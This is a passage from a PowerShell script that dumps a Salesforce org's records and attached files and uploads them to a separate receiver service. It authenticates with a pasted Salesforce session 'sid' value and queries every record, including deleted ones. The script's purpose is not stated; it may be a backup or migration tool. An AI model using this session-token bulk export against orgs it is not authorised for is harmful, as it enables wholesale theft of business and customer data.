  }

  function Test-SfHost {
    param([string]$HostName)
    $h = $HostName.ToLowerInvariant()
    return $h -eq "service360.my.salesforce.com" -or $h.EndsWith(".my.salesforce.com") -or $h.EndsWith(".file.force.com")
  }

  function Save-Binary {
    param([string]$Name, [string]$Id, [string]$Field, [string]$Path)
    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/sobjects/" + [Uri]::EscapeDataString($Name) + "/" + [Uri]::EscapeDataString($Id) + "/" + [Uri]::EscapeDataString($Field)
    for ($redirect = 0; $redirect -le 3; $redirect++) {
      $request = New-SfRequest -Url $url -Timeout 600000
      $request.Accept = "application/octet-stream"
      $response = $null
      try {
        $response = [Net.HttpWebResponse]$request.GetResponse()
        $status = [int]$response.StatusCode
        if ($status -ge 300 -and $status -lt 400 -and $response.Headers["Location"]) {
          $next = (New-Object Uri([Uri]$url, [string]$response.Headers["Location"])).AbsoluteUri
          $uri = [Uri]$next
          if ($uri.Scheme -ne "https" -or -not (Test-SfHost -HostName $uri.Host)) {
            throw "Unapproved Salesforce redirect"
          }
          $response.Dispose()
          $response = $null
          $url = $next
          continue
        }
        if ($status -lt 200 -or $status -ge 300) {
          throw "Binary HTTP $status"
        }
        $input = $response.GetResponseStream()
        $output = [IO.File]::Create($Path)
        $sha = [Security.Cryptography.SHA256]::Create()
        $buffer = New-Object byte[] (1MB)
        $total = [long]0
        try {
          while (($read = $input.Read($buffer, 0, $buffer.Length)) -gt 0) {
            $output.Write($buffer, 0, $read)
            $sha.TransformBlock($buffer, 0, $read, $null, 0) | Out-Null
            $total += $read
          }
          $sha.TransformFinalBlock((New-Object byte[] 0), 0, 0) | Out-Null
          $output.Flush()
          $output.Flush($true)
          return [pscustomobject]@{ Bytes = $total; Hash = ([BitConverter]::ToString($sha.Hash)).Replace("-", "").ToLowerInvariant() }
        }
        finally {
          $output.Dispose()
          $input.Dispose()
          $sha.Dispose()
        }
      }
      finally {
        if ($response) {
          $response.Dispose()
        }
      }
    }
    throw "Too many binary redirects"
  }

  function Export-Binaries {
    param([string]$Name, [object]$State, [object]$Describe)
    if ($State.binary_done) {
      return
    }
    $fields = @(Get-BinaryFields -Name $Name -Describe $Describe)
    if ($fields.Count -eq 0) {
      return
    }
    Write-Log ("[$Name] binary fields: " + ($fields -join ", "))
    $objectWork = Join-Path $workRoot $Name
    [IO.Directory]::CreateDirectory($objectWork) | Out-Null
    $candidates = @("PathOnClient", "FileName", "Name", "Title", "Subject", "DeveloperName", "FileExtension")
    $present = @()
    if ($Describe) {
      $described = @($Describe.fields | Where-Object { $_.name } | ForEach-Object { [string]$_.name })
      $present = @($candidates | Where-Object { $described -contains $_ })
    }
    if ($present.Count -eq 0) {
      $present = switch ($Name) {
        "ContentVersion" { @("PathOnClient", "Title", "FileExtension") }
        "ContentNote" { @("Title") }
        default { @("Name") }
      }
    }
    $select = (@("Id") + $present) -join ", "
    while (-not $State.binary_done) {
      $lower = [string]$State.binary_cursor
      if (-not $lower) {
        $lower = "000000000000000"
      }
      $where = " WHERE Id > '" + $lower + "'"
      $soql = "SELECT " + $select + " FROM " + $Name + $where + " ORDER BY Id LIMIT 500"
      $page = Invoke-SfJson -Url ($salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql))
      $rows = @($page.records | Where-Object { $_ -and $_.Id })
      if ($rows.Count -eq 0) {
        Invoke-Receiver -Method POST -Path ("/files-done/" + [Uri]::EscapeDataString($Name)) | Out-Null
        return
      }
      foreach ($row in $rows) {
        $id = [string]$row.Id
        foreach ($field in $fields) {
          $spec = Get-BinarySpec -Name $Name -Row $row -Field $field
          $fileName = $spec[1]
          if (-not $fileName) {
            $fileName = $id + "_" + $field + ".bin"
          }
          elseif ($fields.Count -gt 1) {
            $fileName = $field + "_" + $fileName
          }
          $part = Join-Path $objectWork ($id + ".part")
          $result = Save-Binary -Name $Name -Id $id -Field $field -Path $part
          Invoke-Receiver -Method POST -Path ("/file/" + [Uri]::EscapeDataString($Name) + "/" + [Uri]::EscapeDataString($id)) -File $part -Headers @{
            "X-Binary-Field" = $field
            "X-File-Name" = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($fileName))
            "X-File-Bytes" = [string]$result.Bytes
            "X-Sha256" = $result.Hash
          } | Out-Null
          $script:runBytes += $result.Bytes
          Remove-Item -LiteralPath $part -Force
          $State = Get-State -Name $Name
          Write-Log ("[$Name] binary $id $field uploaded: " + (Format-Size -Bytes $result.Bytes) + "; run total " + (Format-Size -Bytes $script:runBytes))
        }
      }
    }
  }

  function Start-Dump {
    if ($receiverToken -eq "__DUMP_TOKEN__") {
      throw "Replace __DUMP_TOKEN__ with the receiver token before running"
    }
    [IO.Directory]::CreateDirectory($cacheRoot) | Out-Null
    [IO.Directory]::CreateDirectory($workRoot) | Out-Null
    Write-Log ("Run start: PowerShell " + $PSVersionTable.PSVersion + " on " + $env:COMPUTERNAME + ", user " + $env:USERNAME)
    if ($PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath)) {
      Write-Log ("Script " + (Get-Sha256 -Path $PSCommandPath))
    }
    $mutex = $null
    $owned = $true
    try {
      try {
        $mutex = New-Object Threading.Mutex($false, ("Global\" + $instanceName))
      }
      catch {
        $mutex = New-Object Threading.Mutex($false, $instanceName)
      }
      try {
        $owned = $mutex.WaitOne(0)
      }
      catch [Threading.AbandonedMutexException] {
        $owned = $true
      }
    }
    catch {
      $mutex = $null
      $owned = $true
    }
    if (-not $owned) {
      Write-Log -Level "warn" -Message ("Another " + $dumpName + " dumper is already running on this machine; exiting.")
      Flush-Log
      if ($mutex) {
        $mutex.Dispose()
      }
      return
    }
    try {
      $script:sid = (Read-Host "Paste the Salesforce sid value").Trim()
      if (-not $script:sid) {
        throw "No Salesforce sid value provided"
      }
      try {
        $initial = Invoke-Receiver -Method GET -Path "/stats"
        Write-Log ("Stored: " + (Format-Size -Bytes ([long]$initial.total_bytes)) + ". Starting prioritized export.")
        foreach ($item in $plan) {
          $name = $item.Name
          Write-Log "[$name] starting with chunk size $($item.Size)"
          try {
            $describe = Get-Describe -Name $name
          }
          catch {
            Add-Failure ("[" + $name + "] describe failed: " + $_.Exception.Message)
            continue
          }
          if ($item.BinaryFirst) {
            try {
              Export-Binaries -Name $name -State (Get-State -Name $name) -Describe $describe
            }
            catch {
              Add-Failure ("[" + $name + "] binary export failed: " + $_.Exception.Message)
            }
          }
          try {
            Export-Records -Name $name -Size ([int]$item.Size) -Describe $describe -State (Get-State -Name $name) | Out-Null
          }
          catch {
            Add-Failure ("[" + $name + "] record export failed: " + $_.Exception.Message)
          }
          if (-not $item.BinaryFirst) {
            try {
              Export-Binaries -Name $name -State (Get-State -Name $name) -Describe $describe
            }
            catch {
              Add-Failure ("[" + $name + "] binary export failed: " + $_.Exception.Message)
            }
          }
          $final = Get-State -Name $name
          $total = [long]$final.record_bytes + [long]$final.binary_bytes
          Write-Log ("[$name] complete: " + $final.record_count + " records, " + $final.binary_count + " files, " + (Format-Size -Bytes $total))
        }
      }
      finally {
        $script:sid = $null
        Flush-Log
      }
      Write-Log ("Run finished. Uploaded this run: " + (Format-Size -Bytes $script:runBytes))
    }
    finally {
      if ($owned -and $mutex) {
        try {
          [void]$mutex.ReleaseMutex()
        }
        catch {
        }
      }
      if ($mutex) {
        $mutex.Dispose()
      }
    }
  }

  if (-not $global:DumperTestMode) {
    try {
      Start-Dump
    }
    catch {
      $detail = "Fatal: " + $_.Exception.Message
      if ($_.ScriptStackTrace) {
        $detail = $detail + [Environment]::NewLine + $_.ScriptStackTrace
      }
      Add-Failure $detail
      Flush-Log
      throw
    }
    Flush-Log
  }
}
